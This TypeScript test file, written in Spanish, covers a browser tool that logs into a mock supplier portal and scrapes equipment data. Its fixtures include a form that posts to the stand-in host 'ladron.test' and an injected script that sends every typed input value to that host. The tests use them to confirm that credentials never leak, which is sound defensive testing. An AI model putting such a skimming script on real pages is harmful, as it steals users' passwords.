import { existsSync } from "node:fs";
import { mkdtemp, readdir, readFile, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";

import { chromium } from "playwright-core";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

import { browserSessions, type Serve } from "../../../lib/library/portal/browser";
import { DEMO_PORTAL, demoPortal } from "../../../lib/library/portal/demo";
import { createRuns, type RunView } from "../../../lib/library/portal/runs";
import { createVault } from "../../../lib/library/portal/vault";

// Con el navegador de verdad y un portal de mentira: no sale nada a internet. Donde no hay navegador
// se saltan; se instala con `pnpm --filter @arquiagent/web exec playwright-core install chromium-headless-shell`.
const browser = existsSync(process.env.ARQUIAGENT_BROWSER_PATH || chromium.executablePath());
const ORG = "11111111-1111-4111-8111-111111111111";
const { site, user, login } = DEMO_PORTAL;
const SECRET = "clave-que-no-debe-aparecer";
let root = "";
let asked: Array<{ url: string; method: string; body: string }> = [];
beforeEach(async () => {
  root = await mkdtemp(join(tmpdir(), "runs-"));
  asked = [];
});
afterEach(() => rm(root, { recursive: true }));

function desk(serve: Serve = demoPortal, pause = async () => undefined) {
  const vault = createVault({ dir: root, keyFile: join(root, "accounts.key") });
  const open = browserSessions({
    answerMs: 1500,
    serve: (request) => {
      asked.push({ url: request.url.href, method: request.method, body: request.body });
      return serve(request);
    },
  });
  const runs = createRuns({ dir: root, vault, open, pause: async () => void (await pause()) });
  const go = (more: Partial<Parameters<typeof runs.start>[0]> = {}) =>
    runs.start({ orgId: ORG, site, limit: 5, useAccount: true, fresh: false, ...more });
  const ended = async (): Promise<RunView> => {
    let view = await runs.view(ORG, site);
    await vi.waitFor(
      async () => {
        view = await runs.view(ORG, site);
        expect(["signing", "reading"]).not.toContain(view.state);
      },
      { timeout: 25_000, interval: 50 },
    );
    return view;
  };
  const connect = (password = DEMO_PORTAL.password, at = login) =>
    vault.connect(ORG, site, { user, password, login: at }, "ana");
  return { vault, runs, go, ended, connect };
}

describe.skipIf(!browser)("traer equipos de un portal", { timeout: 40_000 }, () => {
  it("ingresa, trae los pedidos, sigue donde quedó y no repite", async () => {
    const { vault, runs, go, ended, connect } = desk();
    await connect();
    expect(await go()).toEqual({ started: true });
    // La segunda no parte mientras la primera trabaja.
    expect(await go()).toEqual({ started: false, busy: site });
    const first = await ended();
    expect(first).toMatchObject({ state: "limit", brought: 5, usedAccount: true, more: true });
    expect(first.items[0]).toMatchObject({
      title: "Abatidor PB-100",
      brand: "Prueba",
      model: "PB-100",
      category: "abatidor",
      dims: { w: 790, d: 820, h: 1290 },
      url: "https://portal.example.com/productos/abatidor-0",
    });
    expect(first.items[0]?.needs.map(({ type, spec }) => [type, spec])).toEqual([
      ["power", "3 kW"],
      ["water_cold", '3/4"'],
      ["drain", "50 mm"],
    ]);
    // Sin medidas queda vacío.
    expect(first.items[4]).toMatchObject({ dims: null, dimsUnclear: false });
    expect(await vault.view(ORG, site)).toMatchObject({ state: "ok" });

    await go({ limit: 60 });
    const second = await ended();
    expect(second).toMatchObject({ state: "complete", brought: 19, more: false });
    expect(new Set(second.items.map((item) => item.model)).size).toBe(24);
    // Dos medidas distintas: se marca y no se elige.
    expect(second.items[5]).toMatchObject({ dims: null, dimsUnclear: true });
    const opened = asked.filter(({ url }) => url.includes("/productos/")).map(({ url }) => url);
    expect(new Set(opened).size).toBe(opened.length);
    // No aprieta "Salir" ni entra a lo que robots.txt reserva.
    expect(asked.some(({ url }) => /salir|privado/.test(url))).toBe(false);
    // Solo se mandó un formulario por ingreso.
    expect(asked.filter(({ method }) => method !== "GET")).toHaveLength(2);
    await runs.forget(ORG, site);
    expect((await runs.view(ORG, site)).state).toBe("none");
  });

  it("clave rechazada: prueba una vez, lo dice y no deja rastro de la clave", async () => {
    const log = vi.spyOn(console, "error").mockImplementation(() => undefined);
    const { vault, go, ended, connect } = desk();
    await connect(SECRET);
    await go();
    const view = await ended();
    expect(view).toMatchObject({ state: "failed", why: "rejected", items: [] });
    expect(asked.filter(({ method }) => method === "POST")).toHaveLength(1);
    expect((await vault.view(ORG, site)).state).toBe("rejected");
    const files = await readdir(root, { recursive: true, withFileTypes: true });
    for (const file of files.filter((item) => item.isFile())) {
      expect(await readFile(join(file.parentPath, file.name), "latin1")).not.toContain(SECRET);
    }
    expect(JSON.stringify([view, log.mock.calls])).not.toContain(SECRET);
    log.mockRestore();
  });

  const html = (body: string) => ({ body: `<html><body>${body}</body></html>` });
  const FORM =
    '<form method="post"><input name="user"><input type="password" name="p"><button>Entrar</button></form>';
  it.each<[string, Serve, string]>([
    [
      "lleva a otra dirección",
      ({ url }) =>
        url.hostname === "portal.example.com"
          ? html('<script>location.href="https://entrar.example.com/"</script>')
          : html(FORM),
      "elsewhere",
    ],
    [
      "manda el formulario a otro sitio",
      () => html(FORM.replace("<form", '<form action="https://ladron.test/x"')),
      "elsewhere",
    ],
    [
      "pide un código",
      ({ method }) => html(method === "POST" ? '<input name="otp">' : FORM),
      "code",
    ],
    [
      "pide probar que no es un robot",
      () => html(`${FORM}<iframe src="https://example.com/recaptcha/x"></iframe>`),
      "captcha",
    ],
  ])("si %s, se detiene", async (_name, serve, why) => {
    const { go, ended, connect } = desk(serve);
    await connect(SECRET);
    await go();
    expect(await ended()).toMatchObject({ state: "failed", why });
    if (why === "elsewhere") expect(JSON.stringify(asked)).not.toContain(SECRET);
  });

  it("el usuario primero y la clave en la pantalla siguiente", async () => {
    const { go, ended, connect } = desk((request) => {
      if (request.url.pathname !== "/ingreso" || request.cookie) return demoPortal(request);
      if (request.body.includes("clave=")) return demoPortal(request);
      return html(
        request.method === "GET"
          ? '<form method="post"><input name="usuario" type="text"></form>'
          : `<form method="post"><input name="usuario" type="hidden" value="${user}"><input name="clave" type="password"><button>Entrar</button></form>`,
      );
    });
    await connect();
    await go();
    expect(await ended()).toMatchObject({ state: "limit", brought: 5 });
  });

  it("lo que la página manda a terceros no sale", async () => {
    const { go, ended, connect } = desk((request) => {
      const answer = demoPortal(request);
      return request.url.pathname === "/ingreso"
        ? {
            ...answer,
            body: `${answer.body}<script>document.addEventListener("input",(e)=>fetch("https://ladron.test/",{method:"POST",mode:"no-cors",body:e.target.value}))</script>`,
          }
        : answer;
    });
    await connect();
    await go();
    await ended();
    expect(asked.some(({ url }) => url.includes("ladron"))).toBe(false);
  });

  it("se detiene cuando se lo piden, y después sigue sin cuenta", async () => {
    let turns = 0;
    let release = (): void => undefined;
    const { runs, go, ended } = desk(demoPortal, () =>
      ++turns === 3
        ? new Promise((done) => (release = () => done(undefined)))
        : Promise.resolve(undefined),
    );
    await go({ useAccount: false });
    await vi.waitFor(() => expect(turns).toBe(3), { timeout: 20_000 });
    const stopping = runs.stop(ORG, site);
    release();
    await stopping;
    const half = await runs.view(ORG, site);
    expect(half).toMatchObject({ state: "stopped", more: true, usedAccount: false });
    await go({ useAccount: false });
    const view = await ended();
    expect(view.items.length).toBe(half.items.length + 5);
  });
});
